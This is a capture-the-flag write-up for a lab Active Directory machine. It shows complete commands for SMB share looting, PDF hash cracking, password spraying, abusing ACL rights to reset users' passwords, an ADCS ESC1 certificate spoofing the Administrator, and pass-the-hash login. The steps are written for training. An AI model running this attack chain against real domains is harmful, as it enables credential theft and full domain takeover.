Welcome (Easy) Writeup
Difficulty: Easy
Target: 10.1.50.52
Objective: Enumerate the Active Directory environment using provided credentials, escalate privileges, and capture the user and root flags.

### Recon
#### Initial Access and SMB Enumeration
We start with the provided credentials and verify them while enumerating SMB shares.

    nxc smb 10.1.50.52 -u 'e.hills' -p 'Il0vemyj0b2025!' -d WELCOME.local --shares

The credentials are valid. The share Human Resources is readable by our user. We connect to it and download all files.

    smbclient //10.1.50.52/"Human Resources" -U 'WELCOME.local\e.hills%Il0vemyj0b2025!'
    prompt off
    recurse on
    mget *
    exit

This downloads five PDF files. One file stands out: Welcome Start Guide.pdf.

#### Password Cracking and Credential Discovery
We use pdf2john to extract the hash from the protected PDF and crack it with John the Ripper.

    pdf2john "Welcome Start Guide.pdf" > pdf_hash.txt
    john pdf_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

The password is cracked as humanresources. Reading the PDF reveals the default onboarding password: Welcome2025!@.

#### User Enumeration and Password Spray
We enumerate domain users using our initial credentials.

    nxc smb 10.1.50.52 -u 'e.hills' -p 'Il0vemyj0b2025!' -d WELCOME.local --users

We save the usernames to users.txt and spray the default onboarding password.

    nxc smb 10.1.50.52 -u users.txt -p 'Welcome2025!@' -d WELCOME.local --continue-on-success

The spray succeeds against a.harris. We now have valid credentials: a.harris:Welcome2025!@.

### BloodHound Analysis
We collect data using the newly compromised user and import it into BloodHound.

    bloodhound-python -c all -d WELCOME.local -u 'a.harris' -p 'Welcome2025!@' -ns 10.1.50.52 --zip

Using BloodHound Cypher queries, we identify that a.harris is a member of the HR group. Through this group, a.harris holds GenericAll over the user i.park.

![alt text](image.png)
![alt text](image-1.png)
![alt text](image-2.png)

Because a.harris is in the HR group, and the HR group has GenericAll over i.park, we can simply reset i.park's password and log in as them. (The GenericAll edges from Domain Admins/Enterprise Admins pointing to a.harris are just standard AD inheritance; ignore those, we are focusing on what a.harris can control).

### Privilege Escalation
#### Abusing GenericAll to Reset Password
We use the GenericAll privilege to force a password change on i.park.

    bloodyAD -u 'a.harris' -p 'Welcome2025!@' -d WELCOME.local --host 10.1.50.52 set password i.park 'NewPassword123!'
    
Verification confirms the password change.

    bash
    nxc smb 10.1.50.52 -u 'i.park' -p 'NewPassword123!' -d WELCOME.local

#### Lateral Movement to svc_ca
BloodHound reveals that i.park is a member of the HelpDesk group, which has ForceChangePassword over the service account svc_ca. We reset this account as well.


    bloodyAD -u 'i.park' -p 'NewPassword123!' -d WELCOME.local --host 10.1.50.52 set password svc_ca 'NewPassword123!'

### ADCS Exploitation (ESC1)
We enumerate Active Directory Certificate Services using the svc_ca account.


    certipy-ad find -u svc_ca@welcome.local -p 'NewPassword123!' -dc-ip 10.1.50.52 -vulnerable -stdout

![alt text](image-3.png)

The output shows that the Welcome-Template is vulnerable to ESC1. It allows the enrollee to supply a subject and enables client authentication.

We request a certificate spoofing the Domain Administrator.

    certipy-ad req -u svc_ca@welcome.local -p 'NewPassword123!' -dc-ip 10.1.50.52 -target DC01.WELCOME.local -ca WELCOME-CA -template Welcome-Template -upn administrator@welcome.local

Now we own svc_ca. We need to find out what certificate templates we can abuse. Use certipy-ad to scan the Domain Controller's ADCS:

    certipy-ad find -u svc_ca@welcome.local -p 'NewPassword123!' -dc-ip 10.1.50.52 -vulnerable -stdout
    Certipy v5.1.0 - by Oliver Lyak (ly4k)

    [*] Finding certificate templates
    [*] Found 34 certificate templates
    [*] Finding certificate authorities
    [*] Found 1 certificate authority
    [*] Found 12 enabled certificate templates
    [*] Finding issuance policies
    [*] Found 17 issuance policies
    [*] Found 0 OIDs linked to templates
    [*] Retrieving CA configuration for 'WELCOME-CA' via RRP
    [!] Failed to connect to remote registry. Service should be starting now. Trying again...
    [*] Successfully retrieved CA configuration for 'WELCOME-CA'
    [*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
    [!] Error checking web enrollment: timed out
    [!] Use -debug to print a stacktrace
    [!] Error checking web enrollment: timed out
    [!] Use -debug to print a stacktrace
    [*] Enumeration output:
    Certificate Authorities
    0
        CA Name                             : WELCOME-CA
        DNS Name                            : DC01.WELCOME.local
        Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
        Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
        Certificate Validity Start          : 2025-09-13 16:39:33+00:00
        Certificate Validity End            : 2030-09-13 16:49:33+00:00
        Web Enrollment
        HTTP
            Enabled                         : False
        HTTPS
            Enabled                         : False
        User Specified SAN                  : Disabled
        Request Disposition                 : Issue
        Enforce Encryption for Requests     : Enabled
        Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
        Permissions
        Owner                             : WELCOME.LOCAL\Administrators
        Access Rights
            ManageCa                        : WELCOME.LOCAL\Administrators
                                            WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
            ManageCertificates              : WELCOME.LOCAL\Administrators
                                            WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
            Enroll                          : WELCOME.LOCAL\Authenticated Users
    Certificate Templates
    0
        Template Name                       : Welcome-Template
        Display Name                        : Welcome-Template
        Certificate Authorities             : WELCOME-CA
        Enabled                             : True
        Client Authentication               : True
        Enrollment Agent                    : False
        Any Purpose                         : False
        Enrollee Supplies Subject           : True
        Certificate Name Flag               : EnrolleeSuppliesSubject
        Enrollment Flag                     : PublishToDs
        Extended Key Usage                  : Server Authentication
                                            Client Authentication
        Requires Manager Approval           : False
        Requires Key Archival               : False
        Authorized Signatures Required      : 0
        Schema Version                      : 2
        Validity Period                     : 1 year
        Renewal Period                      : 6 weeks
        Minimum RSA Key Length              : 2048
        Template Created                    : 2025-09-14T03:12:52+00:00
        Template Last Modified              : 2025-10-30T02:19:35+00:00
        Permissions
        Enrollment Permissions
            Enrollment Rights               : WELCOME.LOCAL\svc ca
                                            WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
        Object Control Permissions
            Owner                           : WELCOME.LOCAL\Administrator
            Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
            Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
            Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
            Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                            WELCOME.LOCAL\Enterprise Admins
        [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
        [!] Vulnerabilities
        ESC1                              : Enrollee supplies subject and template allows client authentication.
        ESC17                             : Enrollee supplies subject and template allows server authentication.
        [*] Remarks
        ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.

This generates administrator.pfx. We use it to request a TGT and retrieve the Administrator's NT hash.


    certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.50.52 -ns 10.1.50.52

The hash for administrator@welcome.local is 0cf1b799460a39c852068b7c0574677a.

### Flags
Using Pass-the-Hash with the Administrator hash, we log in via WinRM and read the root flag.


    evil-winrm -i 10.1.50.52 -u 'Administrator' -H '0cf1b799460a39c852068b7c0574677a'
    type C:\Users\Administrator\Desktop\root.txt

![alt text](image-4.png)

Using the compromised user credentials, we read the user flag.

    evil-winrm -i 10.1.50.52 -u 'a.harris' -p 'Welcome2025!@'
    type C:\Users\a.harris\Desktop\user.txt
![alt text](image-5.png)